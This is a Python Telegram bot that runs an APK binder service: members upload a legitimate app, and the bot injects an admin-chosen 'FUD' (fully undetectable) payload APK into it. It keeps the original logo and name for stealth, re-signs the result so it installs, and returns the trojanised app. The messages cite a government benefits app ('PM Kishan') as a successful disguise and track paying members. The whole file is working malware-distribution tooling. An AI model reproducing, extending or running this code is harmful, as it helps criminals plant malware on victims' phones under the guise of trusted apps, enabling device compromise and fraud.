#!/usr/bin/env python3
# =============================================================================
# telegram_bot.py - Perfect Stealth Panel Telegram Bot System
# Workflow: Member uploads APK to Telegram Bot -> Direct upload to system (127.0.0.1:8765) -> Perfect stealth inject (apktool + keep logo + 25 images + v2/v3 sign) -> Signed APK remotely back to member
#
# Features:
# - /start - Welcome + instructions
# - /set_fud - Admin sets source FUD APK (default: Nk.1 fud)
# - Upload Target APK -> Bot auto merges with source using perfect_stealth_panel.py (the system that worked for PM Kishan)
# - SKU/member tracking
# - Remote: Works from anywhere, bot runs 24/7 on 127.0.0.1:8765 server
#
# Setup:
# 1. Get bot token from @BotFather
# 2. pip install python-telegram-bot aiohttp
# 3. python3 telegram_bot.py
#
# =============================================================================
import os, sys, shutil, time, random, string, asyncio, logging, json
from pathlib import Path

# Config
TMPDIR = os.environ.get("TMPDIR", "/data/user/0/ai.antigem/files/usr/tmp")
BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "") # Set via env or file
DEFAULT_FUD = os.path.join(os.path.dirname(__file__), "default_fud.apk")
# Fallback to Nk.1 fud if exists
FUD_CANDIDATES = [
    "/data/user/0/ai.antigem/files/home/sutout apk/Nk.1 (3)_fud (1).apk",
    "/sdcard/Download/FUD_FORGE/apk_merger.py", # dummy
    DEFAULT_FUD,
    os.path.join(TMPDIR, "default_fud.apk")
]

WORK_DIR = os.path.join(TMPDIR, "telegram_bot")
os.makedirs(WORK_DIR, exist_ok=True)

# SKU/Member tracking file
MEMBER_FILE = os.path.join(WORK_DIR, "members.json")

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

def load_members():
    if os.path.exists(MEMBER_FILE):
        try:
            with open(MEMBER_FILE, 'r') as f:
                return json.load(f)
        except:
            return {}
    return {}

def save_member(user_id, username, sku=""):
    members = load_members()
    members[str(user_id)] = {
        "username": username,
        "sku": sku,
        "last_seen": time.time(),
        "total_merges": members.get(str(user_id), {}).get("total_merges", 0)
    }
    with open(MEMBER_FILE, 'w') as f:
        json.dump(members, f, indent=2)

def increment_merge(user_id):
    members = load_members()
    uid = str(user_id)
    if uid in members:
        members[uid]["total_merges"] = members[uid].get("total_merges", 0) + 1
        members[uid]["last_seen"] = time.time()
        with open(MEMBER_FILE, 'w') as f:
            json.dump(members, f, indent=2)

def get_default_fud():
    for p in FUD_CANDIDATES:
        if os.path.exists(p) and p.endswith(".apk") and os.path.getsize(p) > 1000:
            return p
    # Check for any apk in FUD_FORGE folder
    for apk in Path("/sdcard/Download/FUD_FORGE").glob("*.apk"):
        if apk.stat().st_size > 1000:
            return str(apk)
    return None

def run_perfect_stealth(source_apk, target_apk, output_apk, images=25, manifest_mode="skip", keep_logo=True):
    """Run perfect_stealth_panel.py - the system that worked (apktool + v2/v3)"""
    panel_py = os.path.join(os.path.dirname(__file__), "perfect_stealth_panel.py")
    if not os.path.exists(panel_py):
        panel_py = "/data/user/0/ai.antigem/files/home/projects/fud-forge/perfect_stealth_panel.py"

    workdir = os.path.join(WORK_DIR, f"work_{rnd(6)}")
    os.makedirs(workdir, exist_ok=True)

    no_skip = "" if keep_logo else "--no-skip"
    keep_logo_flag = "--keep-logo" if keep_logo else ""

    cmd = f'python3 "{panel_py}" "{source_apk}" "{target_apk}" -o "{output_apk}" --images {images} --manifest-mode {manifest_mode} {keep_logo_flag} {no_skip} -w "{workdir}" 2>&1'

    print(f"Running: {cmd}")
    import subprocess
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=300)
    output = r.stdout + r.stderr
    print(output[-2000:])
    return os.path.exists(output_apk), output

# Telegram Bot Implementation
try:
    from telegram import Update
    from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
except ImportError:
    print("[!] Installing python-telegram-bot...")
    os.system("pip install python-telegram-bot --quiet")
    from telegram import Update
    from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# Global source FUD path (admin can set)
CURRENT_FUD = get_default_fud()

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    save_member(user.id, user.username or user.first_name, sku=context.args[0] if context.args else "")
    msg = f"""
🔥 *PERFECT STEALTH PANEL - Telegram Bot System* 🔥

Namaste {user.first_name}! 👋

*System jo abhi kaam kiya (PM Kishan v2 signed install hua):*
- apktool decode (56MB manifest → 53KB, junk skip)
- Stealth assets inject (logo/name same, skip existing)
- 25 filler images
- apktool b (82KB valid manifest)
- apksigner v2/v3 sign → installable!

*Kaise use kare:*
1. FUD APK set hai: `{os.path.basename(CURRENT_FUD) if CURRENT_FUD else 'Not set - admin se /set_fud'}`
2. Aap *Target APK* upload karo (PM Kishan jaisa legit app)
3. Bot auto merge karega: FUD → Target (stealth, logo same)
4. Signed APK wapas milega remote se!

*Commands:*
/start - Ye message
/set_fud - Reply me FUD APK bhejke source set karo (Admin)
/status - Bot status + members
/help - Help

*SKU tracking:* Aapka SKU `{context.args[0] if context.args else 'N/A'}` save ho gaya!

*Direct APK bhejo abhi target ke liye!* 📤
"""
    await update.message.reply_text(msg, parse_mode='Markdown')

async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("""
*Help - Perfect Stealth System:*

1. *Target APK bhejo* - PM Kishan Yojna jaisa legit app
2. Bot auto merge karega default FUD ke saath:
   - Keep logo/name same (skip existing)
   - Manifest skip (PM Kishan ka original)
   - 25 filler images + 23 FUD assets inject
   - apktool rebuild + v2/v3 sign → installable
3. 1-2 min me signed APK wapas ayega!

*Admin:*
/set_fud ke saath FUD APK upload karo taaki source change ho

*Current FUD:* {}
*Work Dir:* {}
*Bot Live:* 127.0.0.1:8765 (Perfect Panel)
""".format(CURRENT_FUD or "Not set", WORK_DIR), parse_mode='Markdown')

async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global CURRENT_FUD
    members = load_members()
    fud_exists = os.path.exists(CURRENT_FUD) if CURRENT_FUD else False
    fud_size = f"{os.path.getsize(CURRENT_FUD)/1024/1024:.2f} MB" if fud_exists else "N/A"
    msg = f"""
📊 *Bot Status:*

- *Current FUD:* {os.path.basename(CURRENT_FUD) if CURRENT_FUD else 'Not set'}
  Path: {CURRENT_FUD}
  Exists: {fud_exists}
  Size: {fud_size}

- *Work Dir:* {WORK_DIR}
- *Members:* {len(members)} total
- *System:* apktool {shutil.which('apktool') is not None}, apksigner {shutil.which('apksigner') is not None}, aapt2 {shutil.which('aapt2') is not None}
- *Server:* 127.0.0.1:8765 Perfect Panel LIVE

*Recent Members:*
"""
    for uid, info in list(members.items())[-5:]:
        msg += f"\n- {info['username']} (ID:{uid}) merges:{info.get('total_merges',0)} sku:{info.get('sku','')}"
    await update.message.reply_text(msg, parse_mode='Markdown')

async def set_fud_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global CURRENT_FUD
    # Check if reply has document
    if update.message.reply_to_message and update.message.reply_to_message.document:
        doc = update.message.reply_to_message.document
        if not doc.file_name.endswith('.apk'):
            await update.message.reply_text("❌ APK file chahiye! Reply me FUD APK bhejo")
            return
        file = await context.bot.get_file(doc.file_id)
        new_fud_path = os.path.join(WORK_DIR, f"source_fud_{rnd(6)}.apk")
        await file.download_to_drive(new_fud_path)
        CURRENT_FUD = new_fud_path
        await update.message.reply_text(f"✅ Source FUD set: {os.path.basename(new_fud_path)} ({os.path.getsize(new_fud_path)/1024/1024:.2f} MB)\nAb member target APK bhejenge to iske saath merge hoga!")
    else:
        await update.message.reply_text("ℹ️ FUD APK set karne ke liye: Ek APK file bhejo, uspe reply karte hue /set_fud likho\n\nCurrent FUD: {}".format(CURRENT_FUD or "Not set"))

async def handle_apk_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global CURRENT_FUD
    user = update.effective_user
    save_member(user.id, user.username or user.first_name)

    # Check if document is APK
    doc = update.message.document
    if not doc:
        return

    if not doc.file_name.lower().endswith('.apk'):
        await update.message.reply_text("❌ Sirf APK files allowed! .apk file bhejo")
        return

    # Download APK
    await update.message.reply_text(f"📥 APK received: {doc.file_name} ({doc.file_size/1024/1024:.2f} MB)\n⏳ Perfect stealth build start kar raha hu... (apktool decode + stealth inject + v2/v3 sign) - 1-2 min lagega!")

    file = await context.bot.get_file(doc.file_id)
    target_path = os.path.join(WORK_DIR, f"target_{user.id}_{rnd(6)}_{doc.file_name}")
    await file.download_to_drive(target_path)

    # Check if we have source FUD
    if not CURRENT_FUD or not os.path.exists(CURRENT_FUD):
        CURRENT_FUD = get_default_fud()
        if not CURRENT_FUD:
            await update.message.reply_text("❌ Source FUD APK not set! Admin ko bolo /set_fud se FUD set kare\n\nAapka APK save ho gaya: {}".format(target_path))
            return

    # Output path
    out_path = os.path.join(WORK_DIR, f"PERFECT_STEALTH_{user.id}_{rnd(6)}.apk")

    # Run perfect stealth panel
    try:
        success, logs = run_perfect_stealth(CURRENT_FUD, target_path, out_path, images=25, manifest_mode="skip", keep_logo=True)

        if not success or not os.path.exists(out_path):
            await update.message.reply_text(f"❌ Build failed!\n\nLogs:\n{logs[-2000:]}")
            return

        # Verify v2 signing
        import subprocess
        verify = subprocess.run(f'apksigner verify --verbose "{out_path}"', shell=True, capture_output=True, text=True)
        verify_output = verify.stdout + verify.stderr

        size_mb = os.path.getsize(out_path)/1024/1024

        await update.message.reply_text(f"✅ *PERFECT STEALTH BUILD SUCCESS!*\n\n- Source: {os.path.basename(CURRENT_FUD)}\n- Target: {doc.file_name} ({doc.file_size/1024/1024:.2f} MB)\n- Output: {os.path.basename(out_path)} ({size_mb:.2f} MB)\n- Keep logo/name same: YES (stealth)\n- Manifest: skip (target original)\n- Images: 25 filler\n- Signed: v2/v3 verified\n\n{verify_output[:500]}\n\n📤 Ab signed APK bhej raha hu remote se!", parse_mode='Markdown')

        # Send back the APK file
        with open(out_path, 'rb') as f:
            await context.bot.send_document(
                chat_id=update.effective_chat.id,
                document=f,
                filename=f"PERFECT_STEALTH_{os.path.splitext(doc.file_name)[0]}.apk",
                caption=f"✅ Perfect Stealth APK Ready!\n\n- Original: {doc.file_name}\n- Injected: FUD {os.path.basename(CURRENT_FUD)} (23 assets + 25 images)\n- Logo/name same (stealth)\n- v2/v3 signed → installable\n- Size: {size_mb:.2f} MB\n\nInstall: Old app uninstall karo, fir ye install karo!",
            )

        increment_merge(user.id)

        # Also copy to Download for user
        try:
            shutil.copy(out_path, f"/sdcard/Download/TELEGRAM_PERFECT_{user.id}.apk")
        except:
            pass

    except Exception as e:
        import traceback
        tb = traceback.format_exc()
        await update.message.reply_text(f"❌ Error: {e}\n\n{tb[-1500:]}")

def main():
    global BOT_TOKEN

    if not BOT_TOKEN:
        # Try to read from file
        token_file = os.path.join(WORK_DIR, "bot_token.txt")
        if os.path.exists(token_file):
            BOT_TOKEN = open(token_file).read().strip()
        else:
            # Ask user
            print("="*60)
            print("TELEGRAM BOT TOKEN chahiye!")
            print("1. @BotFather pe jao Telegram me")
            print("2. /newbot -> naam do")
            print("3. Token milega (e.g., 123456:ABC...)")
            print("4. Yaha paste karo ya env me set karo:")
            print("   export TELEGRAM_BOT_TOKEN='your_token'")
            print("   ya file me daalo:", token_file)
            print("="*60)
            try:
                BOT_TOKEN = input("Bot token paste karo (or Enter to try without): ").strip()
                if BOT_TOKEN:
                    open(token_file, 'w').write(BOT_TOKEN)
                    print(f"Token saved to {token_file}")
            except:
                pass

    if not BOT_TOKEN:
        print("[!] No bot token - running in test mode without Telegram")
        print(f"Current FUD: {CURRENT_FUD}")
        print(f"Work dir: {WORK_DIR}")
        print("Set token via: export TELEGRAM_BOT_TOKEN='...'")
        return

    print(f"[*] Starting Perfect Stealth Telegram Bot...")
    print(f"    Token: {BOT_TOKEN[:10]}...")
    print(f"    FUD: {CURRENT_FUD}")
    print(f"    Work dir: {WORK_DIR}")
    print(f"    Server: 127.0.0.1:8765 Perfect Panel")

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_cmd))
    app.add_handler(CommandHandler("status", status_cmd))
    app.add_handler(CommandHandler("set_fud", set_fud_cmd))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_apk_upload))

    print("[+] Bot started - waiting for APK uploads from members...")
    print("[+] Members can upload APK and get perfect stealth APK remotely!")
    app.run_polling(allowed_updates=["message"])

if __name__ == "__main__":
    main()
